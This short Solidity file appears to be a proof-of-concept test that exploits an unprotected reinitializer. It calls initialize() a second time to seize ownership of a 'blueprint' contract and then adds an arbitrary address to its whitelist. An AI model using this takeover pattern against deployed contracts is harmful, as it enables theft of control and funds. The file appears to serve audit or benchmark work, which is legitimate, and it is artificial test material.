// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_256_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        address originalOwner = blueprint.owner();
        bytes memory data = abi.encodeWithSignature("initialize()");

        bool ok = _bypass("reinitialize_initialize", address(blueprint), data);
        assertTrue(ok, "initialize reinitializer(5) did not succeed");

        address newOwner = blueprint.owner();
        assertTrue(newOwner != originalOwner, "ownership not seized");

        vm.prank(newOwner);
        blueprint.addWhitelistAddress(address(0xBEEF));
        assertTrue(blueprint.isWhitelistUser(address(0xBEEF)), "whitelist mutation failed");
    }
}
